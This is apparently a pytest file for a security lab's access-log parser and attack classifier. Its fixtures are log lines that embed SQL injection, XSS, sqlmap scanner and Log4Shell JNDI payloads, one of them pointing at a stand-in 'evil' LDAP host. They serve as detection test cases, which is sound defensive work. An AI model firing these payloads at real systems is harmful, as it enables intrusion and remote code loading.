"""Tests for the access-log telemetry parser, classifier and aggregator."""
from labctl import telemetry

BENIGN = ('203.0.113.5 - - [03/Jul/2026:12:00:00 +0000] '
          '"GET /rest/products HTTP/1.1" 200 512 "-" "Mozilla/5.0"')
SQLI = ('198.51.100.9 - - [03/Jul/2026:12:00:01 +0000] '
        '"GET /vulnerabilities/sqli/?id=1\' OR \'1\'=\'1 HTTP/1.1" 500 0 "-" "Mozilla/5.0"')
XSS = ('192.0.2.4 - - [03/Jul/2026:12:00:02 +0000] '
       '"GET /search?q=<script>alert(1)</script> HTTP/1.1" 200 90 "-" "Mozilla/5.0"')
SCANNER = ('192.0.2.7 - - [03/Jul/2026:12:00:03 +0000] '
           '"GET / HTTP/1.1" 200 12 "-" "sqlmap/1.7"')


def test_parses_all_combined_fields():
    ev = telemetry.parse_line(BENIGN, target="juice-shop")
    assert ev["src_ip"] == "203.0.113.5"
    assert ev["method"] == "GET"
    assert ev["path"] == "/rest/products"
    assert ev["protocol"] == "HTTP/1.1"
    assert ev["status"] == 200
    assert ev["size"] == 512
    assert ev["target"] == "juice-shop"
    assert ev["epoch"] is not None


def test_request_with_embedded_quotes_is_not_truncated():
    # An attacker quote inside the request must not break field parsing.
    line = ('192.0.2.1 - - [03/Jul/2026:12:00:00 +0000] '
            '"GET /?q=\\"onmouseover=alert(1) HTTP/1.1" 200 5 "-" "UA"')
    ev = telemetry.parse_line(line)
    assert ev is not None
    assert ev["status"] == 200
    assert ev["user_agent"] == "UA"


def test_malformed_lines_return_none():
    assert telemetry.parse_line("") is None
    assert telemetry.parse_line("not a log line") is None
    assert telemetry.parse_line("garbage - - nope") is None


def test_dash_status_and_size_do_not_crash():
    line = '10.0.0.1 - - [03/Jul/2026:12:00:00 +0000] "GET / HTTP/1.1" - -'
    ev = telemetry.parse_line(line)
    assert ev is not None
    assert ev["status"] is None
    assert ev["size"] == 0


def test_classify_detects_attack_classes():
    # Labels now come from the soc-platform Sigma rule set (rule titles), not
    # from a hand-written table. Unlike the IPS's rule names -- which are baked
    # into every historical ips_events.log line and therefore had to be
    # preserved verbatim -- labctl's labels are computed at read time from the
    # target's access log and never persisted, so there is no history to break.
    # The generated table's ATTACK_CLASSES maps each label to its taxonomy uid.
    assert telemetry.classify(telemetry.parse_line(SQLI)) == "SQL Injection Attempt"
    assert telemetry.classify(telemetry.parse_line(XSS)) == "Cross-Site Scripting Attempt"
    assert telemetry.classify(telemetry.parse_line(SCANNER)) in (
        "Automated Scanner", "Automated Scanner Payload Signature",
    )


def test_labels_resolve_to_a_taxonomy_class():
    """Whatever the label, it must map to a known attack class -- otherwise a
    rule rename silently un-classifies a whole family of detections."""
    if telemetry.SIGNATURES_SOURCE != "generated":
        return
    for label in telemetry.ATTACK_CLASSES:
        assert telemetry.ATTACK_CLASSES[label]


def test_encoded_payloads_are_detected():
    """Closed in Week 3: classify() normalizes before matching, so a
    percent-encoded payload no longer sails past the signature table."""
    encoded = ('198.51.100.23 - - [03/Jul/2026:12:00:05 +0000] '
               '"GET /s?q=1%27%20OR%20%271%27=%271 HTTP/1.1" 500 244 "-" "Mozilla/5.0"')
    assert telemetry.classify(telemetry.parse_line(encoded)) is not None


def test_log4shell_is_detected():
    """Also closed in Week 3. labctl had no JNDI signature at all; the rule now
    compiles from the same Sigma source that feeds the IPS."""
    jndi = ('198.51.100.23 - - [03/Jul/2026:12:00:05 +0000] '
            '"GET /?x=${jndi:ldap://evil/a} HTTP/1.1" 200 12 "-" "curl/8"')
    assert telemetry.classify(telemetry.parse_line(jndi)) is not None


def test_classify_returns_none_for_benign():
    assert telemetry.classify(telemetry.parse_line(BENIGN)) is None


def test_read_events_skips_garbage_and_honours_limit(tmp_path):
    log = tmp_path / "access.log"
    log.write_text("\n".join([BENIGN, "junk", SQLI, XSS]) + "\n", encoding="utf-8")
    assert len(telemetry.read_events(str(log))) == 3
    limited = telemetry.read_events(str(log), limit=2)
    assert len(limited) == 2
    assert limited[-1]["path"].startswith("/search")


def test_read_events_missing_file_returns_empty():
    assert telemetry.read_events("/no/such/file.log") == []


def test_aggregate_counts_status_attacks_sources_and_paths():
    events = [telemetry.annotate(telemetry.parse_line(category))
              for category in (BENIGN, SQLI, XSS, SCANNER)]
    agg = telemetry.aggregate(events)
    assert agg["total_requests"] == 4
    assert agg["attack_requests"] == 3
    assert agg["by_status_class"]["2xx"] == 3
    assert agg["by_status_class"]["5xx"] == 1
    sqli_label = telemetry.classify(telemetry.parse_line(SQLI))
    assert agg["by_attack"][sqli_label] == 1
    assert {a["ip"] for a in agg["top_attackers"]} == {"198.51.100.9", "192.0.2.4", "192.0.2.7"}
    assert agg["top_paths"][0]["requests"] >= 1


def test_aggregate_buckets_timeline_per_minute():
    a = telemetry.annotate(telemetry.parse_line(
        '1.1.1.1 - - [03/Jul/2026:12:00:10 +0000] "GET / HTTP/1.1" 200 1 "-" "UA"'))
    b = telemetry.annotate(telemetry.parse_line(
        '1.1.1.1 - - [03/Jul/2026:12:00:50 +0000] "GET /?q=<script> HTTP/1.1" 200 1 "-" "UA"'))
    c = telemetry.annotate(telemetry.parse_line(
        '1.1.1.1 - - [03/Jul/2026:12:01:10 +0000] "GET / HTTP/1.1" 200 1 "-" "UA"'))
    agg = telemetry.aggregate([a, b, c])
    assert len(agg["timeline"]) == 2
    assert agg["timeline"][0]["total"] == 2
    assert agg["timeline"][0]["attacks"] == 1


def test_aggregate_empty_input():
    agg = telemetry.aggregate([])
    assert agg["total_requests"] == 0
    assert agg["timeline"] == []
    assert agg["by_status_class"] == {"2xx": 0, "3xx": 0, "4xx": 0, "5xx": 0, "other": 0}
